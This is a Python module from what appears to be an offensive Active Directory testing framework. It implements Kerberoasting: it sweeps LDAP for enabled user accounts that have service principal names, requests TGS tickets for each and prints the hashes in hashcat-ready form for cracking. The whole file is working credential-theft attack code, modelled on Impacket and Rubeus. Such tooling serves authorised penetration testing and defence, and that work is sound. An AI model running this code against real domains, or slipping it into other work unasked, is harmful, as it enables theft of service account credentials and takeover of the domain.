"""kerberos.kerberoasting — find user accounts with a servicePrincipalName
set and request a TGS for each one, over real Kerberos TGS-REQ (DESIGN.md
§5 credential-access). Mirrors Impacket's GetUserSPNs.py / Rubeus
`kerberoast`.

Needs a valid domain credential (to get a TGT and run the LDAP sweep) but
touches no AD state — READ_ONLY, same as kerberos.as-reproasting.
"""
from __future__ import annotations

from froot.core.module import Finding, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.kerberos_client import KerberosRoastError, kerberoast_hash
from froot.domains.ad.proto.ldap_client import LdapClient

UF_ACCOUNTDISABLE = 2

KERBEROASTABLE_FILTER = (
    "(&(objectCategory=person)(servicePrincipalName=*)"
    f"(!(userAccountControl:1.2.840.113556.1.4.803:={UF_ACCOUNTDISABLE})))"
)


class KerberoastingModule(Module):
    id = "kerberos.kerberoasting"
    phase = Phase.CREDACCESS
    attack_ids = ("T1558.003",)
    summary = "Kerberoast every SPN-bearing user account (request + dump TGS tickets)"
    mirrors = "Impacket GetUserSPNs.py / Rubeus kerberoast"
    requires = ("LDAP_REACHABLE", "VALID_CREDENTIAL")
    options = (
        (("--user",), {"default": None, "help": "roast only this sAMAccountName (skips the LDAP sweep)"}),
    )

    def help_text(self) -> str:
        return super().help_text().replace(f"froot {self.phase.value} ", "froot kerberos ", 1)

    def _candidates(self, ctx: ModuleContext) -> list[tuple[str, str]]:
        target = ctx.require_target()
        client = LdapClient(target, ctx.auth).connect()
        try:
            filt = KERBEROASTABLE_FILTER
            if ctx.params.get("user"):
                filt = f"(&{filt}(sAMAccountName={ctx.params['user']}))"
            results = client.search(filt, attributes=["sAMAccountName", "servicePrincipalName"])
        finally:
            client.close()

        candidates = []
        for r in results:
            sam = str(r.attributes.get("sAMAccountName") or r.dn)
            spns = r.attributes.get("servicePrincipalName") or []
            if spns:
                candidates.append((sam, str(spns[0])))
        return candidates

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        candidates = self._candidates(ctx)

        findings = []
        if not candidates:
            findings.append(Finding(summary="no SPN-bearing user accounts found"))
            return ModuleResult(findings=findings)

        for username, spn in candidates:
            try:
                tickethash = kerberoast_hash(target, ctx.auth, username, spn)
            except KerberosRoastError as exc:
                findings.append(Finding(summary=f"{username} ({spn}): {exc}"))
                continue
            findings.append(
                Finding(
                    # The hash itself goes in the summary (not just `data`)
                    # since echo_outcomes() only ever prints finding.summary
                    # — this is the one thing an operator needs to copy out.
                    summary=f"TGS hash for '{username}' (SPN {spn}, hashcat -m 13100): {tickethash}",
                    severity="high",
                    data={"username": username, "spn": spn, "hash": tickethash},
                )
            )
        return ModuleResult(findings=findings)

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        candidates = self._candidates(ctx)
        names = ", ".join(f"{u} ({s})" for u, s in candidates) or "(none found)"
        return ModuleResult(
            findings=[Finding(summary=f"would attempt to kerberoast {len(candidates)} account(s): {names}")]
        )


default_registry.register(KerberoastingModule())
